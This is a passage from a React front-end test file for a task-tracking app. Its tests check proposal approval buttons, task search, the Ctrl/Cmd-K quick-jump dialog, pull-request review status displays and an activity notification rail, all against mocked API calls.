        title: { base: "Human task", value: "New" }, status: { base: "open", value: "done" } } })],
    });
    render(<App />);
    await userEvent.setup().click(await screen.findByText("Human task"));
    expect(await screen.findByText(/proposes 2 changes/)).toBeInTheDocument();
    expect(screen.getByRole("button", { name: "Approve" })).toBeInTheDocument();
  });

  it("task_detail_proposal_buttons_disable_while_busy", async () => {
    const user = userEvent.setup();
    const t = task({ id: 5, title: "Human task" });
    mocked.getTask.mockResolvedValue({
      ...detail(t),
      proposals: [mkProposal({ id: 7, task_id: 5, version: 3 })],
    });
    let release!: () => void;
    mocked.approveProposal.mockReturnValue(new Promise((r) => { release = () => r(t); }));
    render(<TaskDetail taskId={5} version={0} />);
    const approve = await screen.findByRole("button", { name: "Approve" });
    await user.click(approve);
    expect(screen.getByRole("button", { name: "Approve" })).toBeDisabled();
    expect(screen.getByRole("button", { name: "Reject" })).toBeDisabled();
    // A second click while in flight does nothing.
    fireEvent.click(screen.getByRole("button", { name: "Approve" }));
    expect(mocked.approveProposal).toHaveBeenCalledTimes(1);
    expect(mocked.approveProposal).toHaveBeenCalledWith(7, 3);
    release();
    await waitFor(() => expect(screen.getByRole("button", { name: "Approve" })).toBeEnabled());
    expect(mocked.approveProposal).toHaveBeenCalledTimes(1);
  });
});

describe("task ids", () => {
  it("shows_each_tasks_id_in_the_list", async () => {
    mocked.listTasks.mockResolvedValue([task({ id: 42, title: "Answer agent" })]);
    render(<App />);
    const row = (await screen.findByText("Answer agent")).closest("li")!;
    expect(within(row).getByText("#42")).toBeInTheDocument();
  });

  it("shows_the_id_in_task_detail", async () => {
    const user = userEvent.setup();
    const t = task({ id: 42, title: "Answer agent" });
    mocked.listTasks.mockResolvedValue([t]);
    mocked.getTask.mockResolvedValue(detail(t));
    render(<App />);
    await user.click(await screen.findByText("Answer agent"));
    const pane = await screen.findByRole("region", { name: "Task detail" });
    expect(within(pane).getByText("#42")).toBeInTheDocument();
  });
});

describe("search box", () => {
  const searchSet = () => [
    task({ id: 1, title: "Fix login" }),
    task({ id: 5, title: "Ticket 17" }),
    task({ id: 17, title: "Ship v2", status: "done" }),
  ];
  const rowIds = (region: HTMLElement) =>
    within(region).getAllByRole("listitem").map((li) => within(li).getByText(/^#\d+$/).textContent);

  it("searches_all_tasks_by_id_including_done", async () => {
    const user = userEvent.setup();
    mocked.listTasks.mockResolvedValue(searchSet());
    render(<App />);
    await screen.findByText("Fix login");
    await user.type(screen.getByRole("searchbox", { name: "Search tasks" }), "#17");
    const results = screen.getByRole("region", { name: "Search results" });
    expect(rowIds(results)).toEqual(["#17", "#5"]);
    expect(within(within(results).getAllByRole("listitem")[0]).getByText("Done")).toBeInTheDocument();
    expect(screen.getByRole("heading", { level: 2 })).toHaveTextContent("Search");
  });

  it("searches_by_title_case_insensitive", async () => {
    const user = userEvent.setup();
    mocked.listTasks.mockResolvedValue(searchSet());
    render(<App />);
    await screen.findByText("Fix login");
    await user.type(screen.getByRole("searchbox", { name: "Search tasks" }), "LOGIN");
    expect(rowIds(screen.getByRole("region", { name: "Search results" }))).toEqual(["#1"]);
  });

  it("shows_an_empty_message", async () => {
    const user = userEvent.setup();
    mocked.listTasks.mockResolvedValue(searchSet());
    render(<App />);
    await screen.findByText("Fix login");
    await user.type(screen.getByRole("searchbox", { name: "Search tasks" }), "zzz");
    expect(screen.getByText("No tasks match “zzz”.")).toBeInTheDocument();
  });

  it("escape_and_clear_restore_the_view", async () => {
    const user = userEvent.setup();
    mocked.listTasks.mockResolvedValue(searchSet());
    render(<App />);
    await screen.findByText("Fix login");
    const box = screen.getByRole("searchbox", { name: "Search tasks" });
    await user.type(box, "login");
    await user.keyboard("{Escape}");
    expect(box).toHaveValue("");
    expect(screen.getByRole("heading", { level: 2 })).toHaveTextContent("Open");
    expect(screen.queryByRole("region", { name: "Search results" })).not.toBeInTheDocument();

    await user.type(box, "login");
    await user.click(screen.getByRole("button", { name: "Clear search" }));
    expect(box).toHaveValue("");
    expect(screen.queryByRole("region", { name: "Search results" })).not.toBeInTheDocument();
  });

  it("picking_a_sidebar_view_clears_the_search", async () => {
    const user = userEvent.setup();
    mocked.listTasks.mockResolvedValue(searchSet());
    render(<App />);
    await screen.findByText("Fix login");
    const box = screen.getByRole("searchbox", { name: "Search tasks" });
    await user.type(box, "login");
    await user.click(screen.getByRole("tab", { name: "Done" }));
    expect(box).toHaveValue("");
    expect(screen.getByRole("heading", { level: 2 })).toHaveTextContent("Done");
  });

  it("opening_a_result_keeps_the_query", async () => {
    const user = userEvent.setup();
    const ts = searchSet();
    mocked.listTasks.mockResolvedValue(ts);
    mocked.getTask.mockResolvedValue(detail(ts[2]));
    render(<App />);
    await screen.findByText("Fix login");
    const box = screen.getByRole("searchbox", { name: "Search tasks" });
    await user.type(box, "#17");
    await user.click(screen.getByText("Ship v2"));
    const pane = await screen.findByRole("region", { name: "Task detail" });
    expect(within(pane).getByText("#17")).toBeInTheDocument();
    expect(box).toHaveValue("#17");
  });
});

describe("quick jump", () => {
  it("ctrl_k_opens_quick_jump_even_from_the_quick_add_field", async () => {
    const user = userEvent.setup();
    render(<App />);
    await user.click(screen.getByLabelText("Quick add"));
    await user.keyboard("{Control>}k{/Control}");
    expect(screen.getByRole("dialog", { name: "Jump to task" })).toBeInTheDocument();
    expect(screen.getByRole("combobox", { name: "Jump to task" })).toHaveFocus();
  });

  it("on_mac_cmd_k_opens_it_and_ctrl_k_does_not", async () => {
    vi.spyOn(navigator, "platform", "get").mockReturnValue("MacIntel");
    const user = userEvent.setup();
    render(<App />);
    await user.keyboard("{Control>}k{/Control}");
    expect(screen.queryByRole("dialog", { name: "Jump to task" })).not.toBeInTheDocument();
    await user.keyboard("{Meta>}k{/Meta}");
    expect(screen.getByRole("dialog", { name: "Jump to task" })).toBeInTheDocument();
  });

  it("off_mac_the_meta_key_does_not_open_it", async () => {
    vi.spyOn(navigator, "platform", "get").mockReturnValue("Win32");
    const user = userEvent.setup();
    render(<App />);
    await user.keyboard("{Meta>}k{/Meta}");
    expect(screen.queryByRole("dialog", { name: "Jump to task" })).not.toBeInTheDocument();
  });

  it("works_on_non_latin_keyboard_layouts", () => {
    vi.spyOn(navigator, "platform", "get").mockReturnValue("Win32");
    render(<App />);
    fireEvent.keyDown(window, { key: "л", code: "KeyK", ctrlKey: true });
    expect(screen.getByRole("dialog", { name: "Jump to task" })).toBeInTheDocument();
  });

  it("pressing_it_twice_shows_one_dialog", async () => {
    const user = userEvent.setup();
    render(<App />);
    await user.keyboard("{Control>}k{/Control}");
    await user.keyboard("{Control>}k{/Control}");
    expect(screen.getAllByRole("dialog", { name: "Jump to task" })).toHaveLength(1);
  });

  it("opening_a_done_task_from_the_open_tab_shows_its_detail", async () => {
    const user = userEvent.setup();
    const done = task({ id: 17, title: "Ship v2", status: "done" });
    mocked.listTasks.mockResolvedValue([task({ id: 1, title: "Fix login" }), done]);
    mocked.getTask.mockResolvedValue(detail(done));
    render(<App />);
    await screen.findByText("Fix login");
    await user.keyboard("{Control>}k{/Control}");
    await user.keyboard("#17{Enter}");
    expect(screen.queryByRole("dialog", { name: "Jump to task" })).not.toBeInTheDocument();
    const pane = await screen.findByRole("region", { name: "Task detail" });
    expect(within(pane).getByText("#17")).toBeInTheDocument();
  });

  it("works_from_the_settings_view", async () => {
    const user = userEvent.setup();
    mocked.getSettings.mockResolvedValue({} as never);
    mocked.listTokens.mockResolvedValue([]);
    const t = task({ id: 3, title: "Third" });
    mocked.listTasks.mockResolvedValue([t]);
    mocked.getTask.mockResolvedValue(detail(t));
    render(<App />);
    await screen.findByText("Third");
    await user.click(screen.getByRole("button", { name: "Settings" }));
    await user.keyboard("{Control>}k{/Control}");
    await user.keyboard("3{Enter}");
    expect(await screen.findByRole("region", { name: "Task detail" })).toBeInTheDocument();
  });
});

describe("search review fixes", () => {
  it("esc_with_focus_off_the_input_closes_quick_jump_not_the_task", async () => {
    const user = userEvent.setup();
    const t = task({ id: 3, title: "Keep me open" });
    mocked.listTasks.mockResolvedValue([t]);
    mocked.getTask.mockResolvedValue(detail(t));
    render(<App />);
    await user.click(await screen.findByText("Keep me open"));
    await screen.findByRole("region", { name: "Task detail" });
    await user.keyboard("{Control>}k{/Control}");
    const input = screen.getByRole("combobox", { name: "Jump to task" });
    await user.tab();
    expect(input).toHaveFocus();
    fireEvent.mouseDown(screen.getByRole("dialog", { name: "Jump to task" }));
    await user.keyboard("{Escape}");
    expect(screen.queryByRole("dialog", { name: "Jump to task" })).not.toBeInTheDocument();
    expect(screen.getByRole("region", { name: "Task detail" })).toBeInTheDocument();
  });

  it("unclaimed_in_progress_search_row_says_in_progress_once", async () => {
    const user = userEvent.setup();
    mocked.listTasks.mockResolvedValue([task({ id: 4, title: "Busy", status: "in_progress" })]);
    render(<App />);
    await screen.findByText("Busy");
    await user.type(screen.getByRole("searchbox", { name: "Search tasks" }), "busy");
    const row = within(screen.getByRole("region", { name: "Search results" })).getByRole("listitem");
    expect(within(row).getAllByText("In progress")).toHaveLength(1);
  });

  it("approvals_and_settings_clear_the_search", async () => {
    const user = userEvent.setup();
    const t = task({ id: 1, title: "Fix login" });
    mocked.listTasks.mockResolvedValue([t]);
    mocked.getTask.mockResolvedValue(detail(t));
    mocked.getSettings.mockResolvedValue({} as never);
    mocked.listTokens.mockResolvedValue([]);
    render(<App />);
    await screen.findByText("Fix login");
    for (const name of [/^Approvals/, /^Settings$/]) {
      await user.type(screen.getByRole("searchbox", { name: "Search tasks" }), "login");
      await user.click(screen.getByRole("button", { name }));
      // come back to the tasks view without touching a tab
      await user.keyboard("{Control>}k{/Control}");
      await user.keyboard("#1{Enter}");
      expect(await screen.findByRole("searchbox", { name: "Search tasks" })).toHaveValue("");
    }
  });

});

describe("search polish", () => {
  it("no_match_messages_are_announced", async () => {
    const user = userEvent.setup();
    mocked.listTasks.mockResolvedValue([task({ id: 1, title: "Fix login" })]);
    render(<App />);
    await screen.findByText("Fix login");
    await user.type(screen.getByRole("searchbox", { name: "Search tasks" }), "zzz");
    expect(screen.getByRole("status")).toHaveTextContent("No tasks match “zzz”.");
  });

  it("added_message_reflects_the_search_results", async () => {
    const user = userEvent.setup();
    const login = task({ id: 1, title: "Fix login" });
    const milk = task({ id: 2, title: "Buy milk" });
    mocked.listTasks.mockResolvedValue([login]);
    mocked.createTask.mockImplementation(async () => {
      mocked.listTasks.mockResolvedValue([login, milk]);
      return milk;
    });
    render(<App />);
    await screen.findByText("Fix login");
    await user.type(screen.getByRole("searchbox", { name: "Search tasks" }), "login");
    await user.type(screen.getByLabelText("Quick add"), "Buy milk{Enter}");
    expect(await screen.findByRole("status")).toHaveTextContent("Added “Buy milk” to Open.");
  });
});

const PR_URL = "https://github.com/o/r/pull/2173";
const prInfo = (over: Partial<PrInfo> = {}): PrInfo => ({
  pr_url: PR_URL, state: "open", is_draft: false, merged_at: null,
  last_checked_at: iso(new Date(NOW.getTime() - 5 * 60_000)), last_error: null, error_notified: false, ...over,
});

describe("review lifecycle UI", () => {
  it("review_tab_counts_awaiting", async () => {
    mocked.listTasks.mockResolvedValue([
      task({ id: 1, title: "a", status: "awaiting_review" }),
      task({ id: 2, title: "b", status: "awaiting_review" }),
      task({ id: 3, title: "c" }),
    ]);
    render(<App />);
    const tab = await screen.findByRole("tab", { name: /Review/ });
    await waitFor(() => expect(tab).toHaveTextContent("2"));
    const tabs = screen.getAllByRole("tab").map((t) => t.textContent!.replace(/\d+$/, ""));
    expect(tabs.slice(2, 5)).toEqual(["In progress", "Review", "Agent-ok"]);
    await userEvent.click(tab);
    expect(screen.getByText("Waiting on you or on a PR merge")).toBeInTheDocument();
    expect(screen.getByText("a")).toBeInTheDocument();
    expect(screen.queryByText("c")).not.toBeInTheDocument();
  });

  it("open_view_includes_awaiting_review", async () => {
    mocked.listTasks.mockResolvedValue([task({ id: 1, title: "needs a look", status: "awaiting_review" })]);
    render(<App />);
    expect(await screen.findByText("needs a look")).toBeInTheDocument();
  });

  it("row_note_blocked", async () => {
    mocked.listTasks.mockResolvedValue([task({
      id: 1, title: "t", blocked: true,
      blockers: [
        { blocker: { id: 1, task_id: 1, kind: "task", blocker_task_id: 30, pr_url: null, added_by: "human", added_at: iso(NOW) }, label: "#30", state: "open", cleared: false },
        { blocker: { id: 2, task_id: 1, kind: "pr", blocker_task_id: null, pr_url: PR_URL, added_by: "human", added_at: iso(NOW) }, label: "o/r#2173", state: "open", cleared: false },
      ],
    })]);
    render(<App />);
    const note = await screen.findByText("Blocked by #30, PR o/r#2173");
    expect(note).toHaveClass("agent");
  });

  it("row_note_ready_for_review_amber", async () => {
    mocked.listTasks.mockResolvedValue([task({ id: 1, title: "t", status: "awaiting_review" })]);
    render(<App />);
    expect(await screen.findByText("Ready for your review")).toHaveClass("needs-you");
  });

  it("row_note_pr_state", async () => {
    mocked.listTasks.mockResolvedValue([
      task({ id: 1, title: "a", pr_url: PR_URL, pr: prInfo() }),
      task({ id: 2, title: "b", pr_url: PR_URL, pr: prInfo({ is_draft: true }) }),
      task({ id: 3, title: "c", pr_url: PR_URL, pr: prInfo({ state: "merged" }) }),
      task({ id: 4, title: "d", status: "awaiting_review", pr_url: PR_URL, pr: prInfo({ last_error: "gh: boom" }) }),
    ]);
    render(<App />);
    expect(await screen.findByText("PR o/r#2173 (open)")).toBeInTheDocument();
    expect(screen.getByText("PR o/r#2173 (draft)")).toBeInTheDocument();
    expect(screen.getByText("PR o/r#2173 (merged)")).toBeInTheDocument();
    expect(screen.getByText("PR check failing")).toBeInTheDocument();
    // A task in review says so, PR or not.
    expect(screen.getByText("Ready for your review, PR o/r#2173 (open)")).toHaveClass("needs-you");
  });

  it("pr_field_check_now_calls_api", async () => {
    const user = userEvent.setup();
    const t = task({ id: 1, title: "t", pr_url: PR_URL });
    mocked.getTask.mockResolvedValue({ ...detail(t), pr: prInfo() });
    mocked.checkPrNow.mockResolvedValue();
    render(<TaskDetail taskId={1} version={0} />);
    expect(await screen.findByText("checked 5 min ago")).toBeInTheDocument();
    expect(screen.getByText("open", { selector: ".chip" })).toBeInTheDocument();
    await user.click(screen.getByRole("button", { name: "Check now" }));
    await waitFor(() => expect(mocked.checkPrNow).toHaveBeenCalledWith(PR_URL));
  });

  it("pr_field_shows_cant_check_first_line_and_time", async () => {
    const t = task({ id: 1, title: "t", pr_url: PR_URL });
    mocked.getTask.mockResolvedValue({
      ...detail(t),
      pr: prInfo({ last_error: "gh: not logged in\nrun gh auth login" }),
    });
    render(<TaskDetail taskId={1} version={0} />);
    expect(await screen.findByText("Can't check: gh: not logged in")).toHaveClass("error");
    expect(screen.getByText("checked 5 min ago")).toBeInTheDocument();
    expect(screen.queryByText(/run gh auth login/)).not.toBeInTheDocument();
  });

  it("pr_field_saves_a_typed_reference", async () => {
    const user = userEvent.setup();
    mocked.getTask.mockResolvedValue(detail(task({ id: 1, title: "t" })));
    mocked.updateTask.mockResolvedValue(task({ id: 1, title: "t" }));
    render(<TaskDetail taskId={1} version={0} />);
    await user.click(await screen.findByRole("button", { name: "+ PR" }));
    await user.type(screen.getByLabelText("PR"), "o/r#5{Enter}");
    await waitFor(() => expect(mocked.updateTask).toHaveBeenCalledWith(1, { pr_url: "o/r#5" }));
  });

  it("review_toggle_saves", async () => {
    const user = userEvent.setup();
    mocked.getTask.mockResolvedValue(detail(task({ id: 1, title: "t" })));
    mocked.updateTask.mockResolvedValue(task({ id: 1, title: "t" }));
    render(<TaskDetail taskId={1} version={0} />);
    await user.click(await screen.findByRole("checkbox", { name: "Review before done" }));
    await waitFor(() => expect(mocked.updateTask).toHaveBeenCalledWith(1, { review_required: true }));
  });

  it("status_control_offers_awaiting_review", async () => {
    const user = userEvent.setup();
    mocked.getTask.mockResolvedValue(detail(task({ id: 1, title: "t" })));
    mocked.updateTask.mockResolvedValue(task({ id: 1, title: "t" }));
    render(<TaskDetail taskId={1} version={0} />);
    expect(await screen.findByRole("list", { name: "Status" })).toHaveTextContent("OpenIn progressReviewDone");
    expect(screen.getByText("Open", { selector: "[aria-current=step]" })).toBeInTheDocument();
    await user.click(screen.getByRole("button", { name: "Send to review" }));
    await waitFor(() => expect(mocked.updateTask).toHaveBeenCalledWith(1, { status: "awaiting_review" }));
  });
});

describe("activity rail", () => {
  it("activity_rail_shows_unseen_count", async () => {
    mocked.unseenNotificationCount.mockResolvedValue(2);
    render(<App />);
    expect(await screen.findByLabelText("2 unseen")).toBeInTheDocument();
    expect(mocked.listNotifications).not.toHaveBeenCalled();
  });

  it("unseen_count_failure_does_not_block_refresh", async () => {
    const err = vi.spyOn(console, "error").mockImplementation(() => {});
    mocked.unseenNotificationCount.mockRejectedValue("boom");
    mocked.listTasks.mockResolvedValue([task({ id: 7, title: "still listed" })]);
    render(<App />);
    expect(await screen.findByText("still listed")).toBeInTheDocument();
    expect(screen.getByLabelText("0 unseen")).toBeInTheDocument();
    err.mockRestore();
  });

  it("open_activity_event_switches_view", async () => {
    mocked.listNotifications.mockResolvedValue([mkNotification({ id: 1, title: "#1 check passed" })]);
    render(<App />);
    await waitFor(() => expect(listeners.openActivity).toBeDefined());
    act(() => listeners.openActivity!());
    expect(await screen.findByRole("heading", { name: "Activity" })).toBeInTheDocument();
    expect(await screen.findByText("#1 check passed")).toBeInTheDocument();
  });
});
